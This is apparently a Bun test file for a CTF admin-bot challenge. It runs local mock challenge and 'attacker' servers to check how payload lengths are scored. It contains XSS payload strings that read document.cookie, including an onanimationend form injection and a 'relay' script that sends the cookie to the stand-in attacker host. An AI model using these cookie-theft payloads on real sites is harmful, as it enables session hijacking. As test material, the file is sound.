import { afterAll, expect, test } from "bun:test";

const { runChallenge } =
  await import("/tool/rctf-v2/tests/admin-bot-e2e/tests/helper.ts");
// Without a scorer, only report the length
process.env.SAGEJS_LOCAL = "1";

const challengeSource = await Bun.file(
  new URL("./admin-bot.ts", import.meta.url),
).text();
let challengeMode:
  | "after-success"
  | "console"
  | "history-grow"
  | "prerender"
  | "relay"
  | "shorten"
  | "same-document"
  | "wrong" = "console";
let prerenderExecutions = 0;

const challengeServer = Bun.serve({
  hostname: "0.0.0.0",
  port: 0,
  async fetch(request) {
    const url = new URL(request.url);
    if (url.pathname === "/slow") {
      await Bun.sleep(500);
    }
    if (challengeMode === "prerender" && url.pathname === "/launcher") {
      const destination = url.searchParams.get("destination")!;
      return new Response(
        `<!doctype html><script type="speculationrules">${JSON.stringify({ prerender: [{ source: "list", urls: [destination] }] })}<\/script><script>setTimeout(() => console.log(document.cookie), 300)<\/script>`,
        { headers: { "content-type": "text/html" } },
      );
    }
    if (challengeMode === "prerender" && url.pathname === "/executed") {
      prerenderExecutions++;
      return new Response(null, { status: 204 });
    }
    const script =
      challengeMode === "same-document"
        ? `location.hash = encodeURIComponent('b'.repeat(90)); console.log(document.cookie)`
        : challengeMode === "history-grow"
          ? `history.replaceState(null, '', '#' + encodeURIComponent('h'.repeat(130))); console.log(document.cookie)`
        : challengeMode === "shorten"
          ? `history.replaceState(null, '', '#x'); console.log(document.cookie)`
          : challengeMode === "prerender"
            ? `fetch('/executed'); console.log(document.cookie)`
            : challengeMode === "after-success"
              ? `console.log(document.cookie); location.hash = encodeURIComponent('c'.repeat(120))`
              : challengeMode === "relay"
                ? `location = ${JSON.stringify(`${attackerOrigin}/relay?value=`)} + encodeURIComponent(document.cookie)`
                : challengeMode === "wrong"
                  ? `console.log('flag=not-the-random-value')`
                  : `console.log(document.cookie)`;
    return new Response(`<!doctype html><script>${script}<\/script>`, {
      headers: { "content-type": "text/html" },
    });
  },
});
const challengeOrigin = `http://challenge.sage.localhost:${challengeServer.port}`;
const source = challengeSource
  .replace(
    "async handler(ctx: ChallengeContext): Promise<void> {",
    `async handler(ctx: ChallengeContext): Promise<void> {
    ctx.job.instancerInstances.push({
      type: 'http',
      host: 'challenge.sage.localhost',
      port: ${challengeServer.port},
    })`,
  )
  .replace(
    "await new Promise((resolve) => setTimeout(resolve, 10_000))",
    "await new Promise(resolve => setTimeout(resolve, 750))",
  );

const attackerServer = Bun.serve({
  hostname: "0.0.0.0",
  port: 0,
  fetch(request) {
    const url = new URL(request.url);
    if (url.pathname === "/relay") {
      return new Response(
        `<!doctype html><script>console.log(${JSON.stringify(url.searchParams.get("value"))})<\/script>`,
        { headers: { "content-type": "text/html" } },
      );
    }
    if (url.pathname === "/redirect") {
      return Response.redirect(url.searchParams.get("destination")!, 302);
    }
    if (url.pathname === "/cancel") {
      const canceled = url.searchParams.get("canceled")!;
      const destination = url.searchParams.get("destination")!;
      return new Response(
        `<!doctype html><iframe id=f src=${JSON.stringify(canceled)}></iframe><script>setTimeout(() => { f.remove(); location = ${JSON.stringify(destination)} }, 50)<\/script>`,
        { headers: { "content-type": "text/html" } },
      );
    }
    const destination = url.searchParams.get("destination")!;
    const element = url.pathname === "/iframe" ? "iframe" : "popup";
    const html =
      element === "iframe"
        ? `<!doctype html><iframe src=${JSON.stringify(destination)}></iframe>`
        : `<!doctype html><script>open(${JSON.stringify(destination)})<\/script>`;
    return new Response(html, { headers: { "content-type": "text/html" } });
  },
});
const attackerOrigin = `http://attacker.sage.localhost:${attackerServer.port}`;

afterAll(() => {
  challengeServer.stop(true);
  attackerServer.stop(true);
});

const run = async (url: string) => {
  const result = await runChallenge({ source, inputs: { url } });
  if (!result.success) {
    console.error(result.logs);
  }
  expect(result.success).toBe(true);
  const lengthPattern = /^SOLVED! LONGEST PAYLOAD LENGTH: (\d+)$/;
  const lengthMatch = result.parsed
    .find(
      (entry) => entry.prefix === "challenge" && lengthPattern.test(entry.line),
    )
    ?.line.match(lengthPattern);
  return lengthMatch ? Number(lengthMatch[1]) : null;
};

test("captures synchronous logs in pages, popups, frames, and redirects", async () => {
  challengeMode = "console";
  const payload = "a".repeat(73);
  const destination = `${challengeOrigin}/#${encodeURIComponent(payload)}`;

  expect(await run(destination)).toBe(73);
  expect(
    await run(
      `${attackerOrigin}/popup?destination=${encodeURIComponent(destination)}`,
    ),
  ).toBe(73);
  expect(
    await run(
      `${attackerOrigin}/iframe?destination=${encodeURIComponent(destination)}`,
    ),
  ).toBe(73);
  expect(
    await run(
      `${attackerOrigin}/redirect?destination=${encodeURIComponent(destination)}`,
    ),
  ).toBe(73);
}, 120_000);

test("measures decoded payloads with JavaScript string length", async () => {
  challengeMode = "console";
  const payload = "é😀";
  expect(await run(`${challengeOrigin}/#${encodeURIComponent(payload)}`)).toBe(
    payload.length,
  );
});

test("measures payloads before browser-hidden fragment directives", async () => {
  challengeMode = "console";
  const payload =
    "<form style=animation:flash onanimationend=console.log(cookie)><select name=attributes id=tagName>";
  const malformedDirective = ":~:text=%ED%A0%80";
  const destination = `${challengeOrigin}/#${encodeURIComponent(payload)}${malformedDirective}`;

  expect(await run(destination)).toBe(payload.length);
  expect(
    await run(
      `${attackerOrigin}/popup?destination=${encodeURIComponent(destination)}`,
    ),
  ).toBe(payload.length);
  expect(
    await run(
      `${attackerOrigin}/iframe?destination=${encodeURIComponent(destination)}`,
    ),
  ).toBe(payload.length);
  expect(
    await run(
      `${attackerOrigin}/redirect?destination=${encodeURIComponent(destination)}`,
    ),
  ).toBe(payload.length);
}, 120_000);

test("does not count canceled navigation attempts", async () => {
  challengeMode = "console";
  const canceled = `${challengeOrigin}/slow#${"x".repeat(200)}`;
  const destination = `${challengeOrigin}/#short`;
  expect(
    await run(
      `${attackerOrigin}/cancel?canceled=${encodeURIComponent(canceled)}&destination=${encodeURIComponent(destination)}`,
    ),
  ).toBe(5);
});

test("does not count or execute speculative fetches", async () => {
  challengeMode = "prerender";
  prerenderExecutions = 0;
  const payload = "p".repeat(87);
  const destination = `${challengeOrigin}/prerender-target#${payload}`;
  expect(
    await run(
      `${challengeOrigin}/launcher?destination=${encodeURIComponent(destination)}#short`,
    ),
  ).toBe(5);
  expect(prerenderExecutions).toBe(0);
});

test("accepts the exact cookie logged from a different origin", async () => {
  challengeMode = "relay";
  expect(await run(`${challengeOrigin}/#relay-payload`)).toBe(13);
});

test("publishes successful results to the scorer", async () => {
  challengeMode = "console";
  let received: { authorization: string | null; body: unknown } | null = null;
  const scorer = Bun.serve({
    hostname: "127.0.0.1",
    port: 0,
    async fetch(request) {
      received = {
        authorization: request.headers.get("authorization"),
        body: await request.json(),
      };
      return Response.json({
        bestScore: 61,
        place: 2,
        points: 354,
        improved: true,
      });
    },
  });
  const oldUrl = process.env.SAGEJS_SCORER_URL;
  const oldSecret = process.env.SAGEJS_SCORER_SECRET;
  process.env.SAGEJS_SCORER_URL = `http://127.0.0.1:${scorer.port}`;
  process.env.SAGEJS_SCORER_SECRET = "test-scorer-secret";

  try {
    expect(await run(`${challengeOrigin}/#${"s".repeat(61)}`)).toBe(61);
    expect(received).toEqual({
      authorization: "Bearer test-scorer-secret",
      body: { userId: "test-user", challengeId: "web-sagejs", score: 61 },
    });
  } finally {
    scorer.stop(true);
    if (oldUrl === undefined) delete process.env.SAGEJS_SCORER_URL;
    else process.env.SAGEJS_SCORER_URL = oldUrl;
    if (oldSecret === undefined) delete process.env.SAGEJS_SCORER_SECRET;
    else process.env.SAGEJS_SCORER_SECRET = oldSecret;
  }
});

test("counts payloads before success and rejects incorrect output values", async () => {
  challengeMode = "same-document";
  expect(await run(`${challengeOrigin}/#short`)).toBe(90);

  challengeMode = "history-grow";
  expect(await run(`${challengeOrigin}/#short`)).toBe(130);

  challengeMode = "shorten";
  expect(await run(`${challengeOrigin}/#${"d".repeat(110)}`)).toBe(110);

  challengeMode = "after-success";
  expect(await run(`${challengeOrigin}/#short`)).toBe(5);

  challengeMode = "console";
  expect(
    await run(`http://attacker.sage.localhost:${challengeServer.port}/#fake`),
  ).toBeNull();
  challengeMode = "wrong";
  expect(await run(`${challengeOrigin}/#wrong-value`)).toBeNull();
  challengeMode = "console";
  expect(await run(`${challengeOrigin}/#${"x".repeat(501)}`)).toBe(501);
}, 120_000);
